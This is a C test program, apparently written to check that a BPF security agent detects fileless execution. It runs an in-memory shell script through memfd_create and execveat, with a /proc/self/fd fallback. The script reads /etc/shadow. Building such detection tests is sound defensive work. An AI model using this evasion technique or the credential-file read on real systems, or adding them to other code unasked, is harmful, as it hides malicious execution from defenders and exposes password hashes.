/*
 * fileless_exec.c — Demonstrate fileless execution via memfd_create + execveat.
 *
 * This program:
 *   1. Creates an anonymous in-memory file descriptor via memfd_create(2).
 *   2. Writes a minimal shell script to the fd that attempts to read /etc/shadow.
 *   3. Executes the in-memory script via execveat(2) with AT_EMPTY_PATH, never
 *      touching the filesystem with a named executable.
 *
 * The execveat syscall with AT_EMPTY_PATH is the key indicator that the
 * rtt-bpf-agent must catch.  The program does not create any file on disk.
 *
 * Compile:
 *   gcc -o fileless_exec fileless_exec.c
 *
 * Usage:
 *   ./fileless_exec
 *
 * For Class H2: the in-memory script reads /etc/shadow; the BPF agent must
 * generate an alert for this access.
 */

#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

/* AT_EMPTY_PATH — pass fd directly without a path component */
#ifndef AT_EMPTY_PATH
#define AT_EMPTY_PATH 0x1000
#endif

/* MFD_CLOEXEC — close-on-exec flag for memfd_create */
#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC 1U
#endif

/*
 * Portable wrappers for syscalls that may not be in the libc headers on
 * older distros.
 */
static inline int rtt_memfd_create(const char *name, unsigned int flags)
{
    return (int)syscall(SYS_memfd_create, name, flags);
}

static inline int rtt_execveat(int dirfd, const char *pathname,
                                char *const argv[], char *const envp[],
                                int flags)
{
    return (int)syscall(SYS_execveat, dirfd, pathname, argv, envp, flags);
}

int main(void)
{
    /* Step 1: Create an anonymous in-memory fd named "evil". */
    int fd = rtt_memfd_create("evil", MFD_CLOEXEC);
    if (fd < 0) {
        perror("memfd_create");
        return 1;
    }

    /*
     * Step 2: Write a POSIX shell script that reads /etc/shadow.
     * The shebang line is required; the kernel's binfmt_script handler uses
     * it to find the interpreter even for in-memory fds.
     */
    const char *script =
        "#!/bin/sh\n"
        "# fileless_exec: in-memory script (Class H2)\n"
        "cat /etc/shadow 2>/dev/null || echo 'shadow not readable'\n";

    ssize_t written = write(fd, script, strlen(script));
    if (written < 0) {
        perror("write");
        close(fd);
        return 1;
    }

    /* Step 3: Seek back to the beginning before exec. */
    if (lseek(fd, 0, SEEK_SET) < 0) {
        perror("lseek");
        close(fd);
        return 1;
    }

    /*
     * Step 4: Execute the in-memory script via execveat with AT_EMPTY_PATH.
     * - dirfd = fd (the memfd)
     * - pathname = "" (empty path — use dirfd directly)
     * - flags = AT_EMPTY_PATH
     *
     * The BPF agent should observe this execveat call and the subsequent
     * open of /etc/shadow by the interpreter.
     */
    char *argv[] = {"fileless_evil", NULL};
    char *envp[] = {NULL};

    rtt_execveat(fd, "", argv, envp, AT_EMPTY_PATH);

    /*
     * If we reach here, execveat failed.  This is expected on kernels that
     * do not support executing memfd scripts via binfmt_script (requires the
     * kernel to follow the /proc/self/fd/<n> path for the interpreter).
     * Fall back to a direct /proc/self/fd trick.
     */
    char proc_path[64];
    snprintf(proc_path, sizeof(proc_path), "/proc/self/fd/%d", fd);

    char *argv2[] = {proc_path, NULL};
    execve(proc_path, argv2, envp);

    /* Both exec paths failed — report the error. */
    fprintf(stderr, "execveat and execve both failed: %s\n", strerror(errno));
    close(fd);
    return 1;
}
